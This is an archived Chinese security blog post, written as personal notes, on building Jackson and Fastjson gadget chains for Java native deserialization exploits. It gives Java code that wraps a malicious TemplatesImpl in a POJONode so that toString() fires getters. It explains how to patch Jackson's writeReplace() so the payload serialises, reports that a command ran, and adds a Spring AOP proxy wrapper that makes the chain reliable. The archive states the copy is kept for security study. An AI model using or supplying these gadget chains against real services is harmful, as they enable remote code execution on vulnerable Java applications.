---
title: jackson&fastjson在原生反序列化上的利用
author: Potatowo
blog_name: Potatowo
blog_url: https://blog.potatowo.top/
source_url: https://blog.potatowo.top/2025/01/02/jackson-fastjson%E5%9C%A8%E5%8E%9F%E7%94%9F%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E4%B8%8A%E7%9A%84%E5%88%A9%E7%94%A8
published_at: '2025-01-02'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- WEB
summary: jackson&fastjson在原生反序列化上的利用
license: 版权归原作者所有
content_hash: sha256:c19695526c2dec387c0f0c5984d14e363130080098e7cf0639e315b5ee7a2b71
---

> **原文标题**：jackson&fastjson在原生反序列化上的利用
> **作者 / 博客**：Potatowo（[Potatowo](https://blog.potatowo.top/)）
> **原文链接**：<https://blog.potatowo.top/2025/01/02/jackson-fastjson%E5%9C%A8%E5%8E%9F%E7%94%9F%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E4%B8%8A%E7%9A%84%E5%88%A9%E7%94%A8>
> **发布日期**：2025-01-02 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

***主要是自用！！！***

## fastjson

见前面fastjson原生反序列化部分

## jackson

主要漏洞入口点在于POJONode.toString()，与fastjson类似的，当我们对一个能够包含对象的一个东西进行toString()时，为了尽量体现它的属性必然会去获取属性的值，而和fastjson相似的，jackson也是通过调用getter来获取对象值，具体过程在这不详细分析

```java
POJONode pojoNode = new POJONode(getTemplates());
```

对pojoNode触发toString()即可

链子很多，不多写了，直接序列化POJONode会报错如下：

![](./images/01.webp)

跟踪一下调用栈发现是在序列化过程中调用了一下writeReplace()

![](./images/02.webp)

writeReplace()

![](./images/03.webp)

更进一步地，抛出了异常

从异常内容

`Cannot read the array length because "this.namesArray" is null (through reference chain: org.apache.xalan.xsltc.trax.TemplatesImpl["outputProperties"])`

简单调试一下可推断出是我们构造的恶意字节码中的那个类中namesArray属性缺了，我们当时确实没有给这个类进行过除了静态代码块外的其他操作了，后续我调了半天也没成功，被逼无奈想出下下策

![](./images/04.webp)

直接把`com.fasterxml.jackson.databind`的源码下下来，拷到项目目录下，然后注释了这个writeReplace()

然后就不会出现writeObject过程中的报错了

得到序列化后base64字符串后，我们删了那个源码进行反序列化看看反序列化有没有影响，成功执行命令

![](./images/05.webp)

使用此方法具有一定的不稳定性，调试过程发现跟进到invoke getter的时候，会发现将getter组成了一个数组，每次启动程序时该getter数组的顺序是不固定的，怎样稳定下来，参考文章：[从JSON1链中学习处理JACKSON链的不稳定性](https://xz.aliyun.com/news/12292?time__1311=eqUxu7emqiqDwhxBuodQ90xmO0D9DGq2IpD&u_atoken=d79eb9bd5f465147d359fff8cf991b14&u_asig=1a0c399f17441021471758775e00e7)

### 稳定jackson链

```java
public static Object makeTemplatesImplAopProxy(String cmd) throws Exception {
    AdvisedSupport advisedSupport = new AdvisedSupport();
    advisedSupport.setTarget(makeTemplatesImpl(cmd));
    Constructor constructor = Class.forName("org.springframework.aop.framework.JdkDynamicAopProxy").getConstructor(AdvisedSupport.class);
    constructor.setAccessible(true);
    InvocationHandler handler = (InvocationHandler) constructor.newInstance(advisedSupport);
    Object proxy = Proxy.newProxyInstance(ClassLoader.getSystemClassLoader(), new Class[]{Templates.class}, handler);
    return proxy;
}
```
